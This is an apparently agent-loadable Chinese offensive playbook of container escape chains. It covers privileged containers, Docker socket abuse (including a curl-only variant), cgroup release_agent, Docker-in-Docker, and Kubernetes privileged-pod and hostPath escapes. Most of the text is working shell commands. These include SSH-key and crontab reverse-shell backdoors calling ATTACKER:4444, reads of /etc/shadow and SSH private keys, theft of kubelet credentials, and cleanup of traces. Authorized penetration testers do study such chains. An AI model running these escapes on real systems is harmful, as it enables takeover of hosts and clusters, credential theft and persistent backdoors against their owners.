# Docker 逃逸链与 Kubernetes 逃逸路径

> **加载判据**：当需要逐步的容器逃逸链——涵盖常见配置错误、Docker-in-Docker 场景与 Kubernetes 特有的逃逸序列——时加载本文。
## 1. 逃逸链：特权容器 → 宿主机 root

### 1.1 完整链（挂载 + chroot）

```bash
# 第 1 步：确认特权模式
cat /proc/self/status | grep CapEff
# 预期：0000003fffffffff（或较新内核上的 000001ffffffffff）

# 第 2 步：识别宿主机磁盘
fdisk -l 2>/dev/null
# /dev/sda1（典型虚拟机）或 /dev/nvme0n1p1（云环境）

# 第 3 步：挂载宿主机根文件系统
mkdir -p /mnt/hostroot
mount /dev/sda1 /mnt/hostroot

# 第 4 步：chroot 到宿主机
chroot /mnt/hostroot bash

# 第 5 步：持久化 — 添加 SSH 公钥
mkdir -p /root/.ssh
echo "ssh-rsa AAAA... attacker@box" >> /root/.ssh/authorized_keys

# 第 6 步：清理（可选 — 移除 chroot 痕迹）
exit
umount /mnt/hostroot
```

### 1.2 完整链（nsenter — 更干净）

```bash
# 第 1 步：确认特权 + 可看到宿主机 PID
ls /proc/1/root/etc/hostname
# 若可读 → 宿主机 PID 命名空间被共享，或我们具备特权

# 第 2 步：nsenter 进入宿主机的所有命名空间
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash

# 第 3 步：此时已在宿主机上下文中运行
whoami    # root
hostname  # 宿主机主机名
```## 2. 逃逸链：Docker socket → 宿主机 root

### 2.1 有 Docker CLI 可用时

```bash
# 第 1 步：确认 socket 可访问
ls -la /var/run/docker.sock
docker ps    # 列出运行中的容器

# 第 2 步：启动特权逃逸容器
docker run -d --privileged --pid=host \
  -v /:/hostfs \
  --name escape alpine sleep 3600

# 第 3 步：exec 进入逃逸容器
docker exec -it escape chroot /hostfs bash

# 第 4 步：持久化
echo 'ssh-rsa AAAA...' >> /root/.ssh/authorized_keys
# 或添加 cron 后门：
echo '* * * * * root bash -i >& /dev/tcp/ATTACKER/4444 0>&1' >> /etc/crontab

# 第 5 步：清理
exit
docker rm -f escape
```

### 2.2 无 Docker CLI（仅 curl）

```bash
# 第 1 步：列出宿主机上可用的镜像
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json \
  | python3 -c "import sys,json; [print(i['RepoTags']) for i in json.load(sys.stdin)]"

# 第 2 步：创建容器
CONTAINER_ID=$(curl -s --unix-socket /var/run/docker.sock \
  -X POST http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Tty":true,"OpenStdin":true,
       "HostConfig":{"Binds":["/:/host"],"Privileged":true}}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['Id'])")

# 第 3 步：启动容器
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/${CONTAINER_ID}/start"

# 第 4 步：执行命令（读取宿主机 shadow）
EXEC_ID=$(curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/${CONTAINER_ID}/exec" \
  -H "Content-Type: application/json" \
  -d '{"Cmd":["cat","/host/etc/shadow"],"AttachStdout":true}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['Id'])")

curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/exec/${EXEC_ID}/start" \
  -H "Content-Type: application/json" \
  -d '{"Tty":true}'

# 第 5 步：清理
curl -s --unix-socket /var/run/docker.sock \
  -X DELETE "http://localhost/containers/${CONTAINER_ID}?force=true"
```## 3. 逃逸链：CGROUP RELEASE_AGENT → 宿主机命令执行

```bash
# 第 1 步：确认 cgroup v1 + CAP_SYS_ADMIN
mount | grep cgroup
# 查找 "cgroup"（而不是 "cgroup2"）
grep CapEff /proc/self/status
# 至少需要 CAP_SYS_ADMIN

# 第 2 步：找到可写的 cgroup 挂载点
d=$(dirname $(ls -x /s*/fs/c*/*/r* 2>/dev/null | head -n1))
[ -z "$d" ] && echo "No writable cgroup found" && exit 1

# 第 3 步：创建子 cgroup
mkdir -p "$d/escape"

# 第 4 步：启用释放通知
echo 1 > "$d/escape/notify_on_release"

# 第 5 步：将 release_agent 指向我们在宿主机上的脚本
host_path=$(sed -n 's/.*\bperdir=\([^,]*\).*/\1/p' /etc/mtab)
# 若找不到 perdir 时的备选方案：
[ -z "$host_path" ] && host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > "$d/release_agent"

# 第 6 步：创建命令脚本（将在宿主机上执行）
cat > /cmd << 'EOF'
#!/bin/sh
id > /output
cat /etc/hostname >> /output
cat /etc/shadow >> /output
EOF
chmod +x /cmd

# 第 7 步：触发 — 将进程加入 cgroup 后退出
sh -c "echo \$\$ > $d/escape/cgroup.procs"
sleep 2

# 第 8 步：读取结果
cat /output
```## 4. DOCKER-IN-DOCKER（DinD）逃逸

### 4.1 嵌套 Docker → 宿主机

```bash
# 场景：运行在拥有自身 Docker daemon 的 DinD 容器内
# 内层 Docker socket 控制的是 DinD daemon，而非宿主机

# 第 1 步：检查我们在与哪个 Docker 通信
docker info 2>/dev/null | grep "Docker Root Dir"
# /var/lib/docker → 内层 daemon
# 其他路径 → 可能是宿主机 socket

# 第 2 步：寻找宿主机 socket 挂载
find / -name "docker.sock" 2>/dev/null
# /var/run/docker.sock → 可能是宿主机的
# /run/docker.sock → 内层 daemon 的

# 第 3 步：若内层 DinD 相对于宿主机是特权的：
# DinD 容器本身可看到宿主机设备
fdisk -l 2>/dev/null
# 若能看到宿主机磁盘 → 挂载它

# 第 4 步：穿越各层逃逸
# 内层容器 → DinD 容器（通过 DinD socket）→ 宿主机（通过特权挂载）
```

### 4.2 转发了宿主机 Docker socket 的 DinD

```bash
# 常见 CI/CD 模式：DinD 带 -v /var/run/docker.sock:/var/run/docker.sock
# 这意味着 DinD 容器控制的是宿主机 Docker daemon

# 第 1 步：在内层容器内，若可访问 Docker socket：
docker -H unix:///var/run/docker.sock run -v /:/host --privileged alpine chroot /host bash

# 第 2 步：这个新容器在宿主机上运行，拥有完全访问权限
```## 5. KUBERNETES 特有逃逸路径

### 5.1 特权 Pod → 节点

```bash
# 第 1 步：确认处于 Kubernetes 中
ls /var/run/secrets/kubernetes.io/serviceaccount/
cat /etc/hostname    # pod 名称格式

# 第 2 步：若 Pod 是特权的
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
# 此时已在 Kubernetes 节点上

# 第 3 步：从节点访问 kubelet 凭据
cat /var/lib/kubelet/config.yaml
ls /etc/kubernetes/pki/    # 集群证书
```

### 5.2 服务账户 → 创建特权 Pod

```bash
# 第 1 步：读取当前 SA 令牌
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
API="https://kubernetes.default.svc"

# 第 2 步：检查权限
curl -sk "$API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$NS\"}}"

# 第 3 步：若可创建 pod → 创建特权逃逸 pod
curl -sk "$API/api/v1/namespaces/$NS/pods" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "apiVersion": "v1",
    "kind": "Pod",
    "metadata": {"name": "escape-pod"},
    "spec": {
      "hostPID": true,
      "hostNetwork": true,
      "containers": [{
        "name": "escape",
        "image": "alpine",
        "command": ["/bin/sh","-c","nsenter --target 1 --mount --uts --ipc --net --pid -- bash -c \"cat /etc/shadow > /tmp/shadow\"; sleep 3600"],
        "securityContext": {"privileged": true},
        "volumeMounts": [{"name":"hostfs","mountPath":"/host"}]
      }],
      "volumes": [{"name":"hostfs","hostPath":{"path":"/"}}]
    }
  }'

# 第 4 步：exec 进入逃逸 pod
curl -sk "$API/api/v1/namespaces/$NS/pods/escape-pod/exec?command=/bin/sh&stdin=true&stdout=true&tty=true" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Upgrade: websocket" \
  -H "Connection: Upgrade"
```

### 5.3 hostPath 卷 → 节点文件系统

```bash
# 若 Pod 挂载了 hostPath 卷（即使是非特权的）：
# 第 1 步：检查挂载点
mount | grep -v "overlay\|tmpfs\|proc\|cgroup"

# 第 2 步：若存在 /host 或类似路径：
ls /host/etc/shadow      # 读取节点的 shadow
cat /host/root/.ssh/id_rsa   # SSH 密钥

# 第 3 步：写入宿主机以实现持久化
echo '* * * * * root bash -i >& /dev/tcp/ATTACKER/4444 0>&1' >> /host/etc/crontab
```## 6. 逃逸链选择矩阵

| 可用条件 | 最佳逃逸链 | 章节 |
|---|---|---|
| `--privileged` 标志 | 挂载宿主机磁盘 + chroot | §1.1 |
| `--privileged` + hostPID | nsenter -t 1 | §1.2 |
| 已挂载 Docker socket | 创建特权容器 | §2 |
| CAP_SYS_ADMIN + cgroup v1 | 写 release_agent | §3 |
| CAP_SYS_PTRACE + hostPID | 进程注入 | SKILL.md §3.2 |
| CAP_DAC_READ_SEARCH | Shocker（open_by_handle_at） | SKILL.md §3.4 |
| 具备 pod/create RBAC 的 K8s SA | 创建特权 pod | §5.2 |
| K8s hostPath 卷 | 读写节点文件系统 | §5.3 |
| 存在漏洞的内核 | 内核漏洞利用 | linux-privilege-escalation |
| 存在漏洞的 runc（<1.0.0-rc6） | CVE-2019-5736 | SKILL.md §8 |
| 带宿主机 socket 的 DinD | 双跳逃逸 | §4.2 |
